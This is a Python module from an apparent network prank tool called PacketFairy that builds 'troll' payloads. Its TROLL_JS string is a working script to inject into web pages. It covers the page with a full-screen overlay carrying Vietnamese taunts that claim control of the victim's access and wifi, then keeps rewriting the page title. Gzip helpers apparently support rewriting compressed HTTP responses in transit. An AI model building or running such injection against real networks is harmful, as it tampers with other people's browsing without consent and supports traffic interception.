# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""Payload builders for the troll spells."""
from __future__ import annotations

import gzip
import zlib
from pathlib import Path

_ASSETS = Path(__file__).resolve().parent.parent / "assets"

TROLL_JS = """<script>(function(){
if(window.__pf)return;window.__pf=1;
var v=document.createElement('div');
v.style.cssText='position:fixed;inset:0;z-index:2147483647;background:rgba(5,5,12,.93);'
+'color:#0f6;font:700 26px monospace;display:flex;flex-direction:column;'
+'align-items:center;justify-content:center;gap:14px;text-align:center';
var s=document.createElement('div');s.style.fontSize='64px';
var t=document.createElement('div');t.textContent='PacketFairy da chiem quyen truy cap cua ban...';
v.appendChild(s);v.appendChild(t);
(document.body||document.documentElement).appendChild(v);
var n=10,msgs=['NGU DI EM!','2H SANG ROI!','WIFI LA CUA TUI 😈'];
var f=function(){
  s.textContent=['😈','🥱','🌙','💀'][n%4];
  if(n>0){t.textContent='Dang dem nguoc... '+n+'s';n--;setTimeout(f,1000);}
  else{v.style.display='none';var i=0;
    setInterval(function(){document.title='=> '+msgs[i++%msgs.length];},900);}
};f();})();</script>"""


_FALLBACK_JPEG_B64 = (
    "/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRof"
    "Hh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPDs0NDT/wAALCAABAAEBAREA/8QAFAAB"
    "AQAAAAAAAAAAAAAAAAAAAAv/xAAUEAEAAAAAAAAAAAAAAAAAAAAA/8QAFBEBAAAAAAAAAAAA"
    "AAAAAAAAAP/aAAwDAQACEQMRAD8AmAA//9k="
)


def load_meme() -> bytes:
    """Load the meme image shipped with the project (falls back to a tiny JPEG)."""
    path = _ASSETS / "meme.jpg"
    if path.exists():
        return path.read_bytes()
    import base64

    return base64.b64decode(_FALLBACK_JPEG_B64)


def gunzip(data: bytes) -> bytes:
    """Decompress a gzip or deflate body; raises on failure."""
    try:
        return gzip.decompress(data)
    except OSError:
        return zlib.decompress(data)


def gzip_bytes(data: bytes) -> bytes:
    """Compress with a raw gzip writer (deterministic header, no mtime)."""
    import io

    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as gz:
        gz.write(data)
    return buf.getvalue()
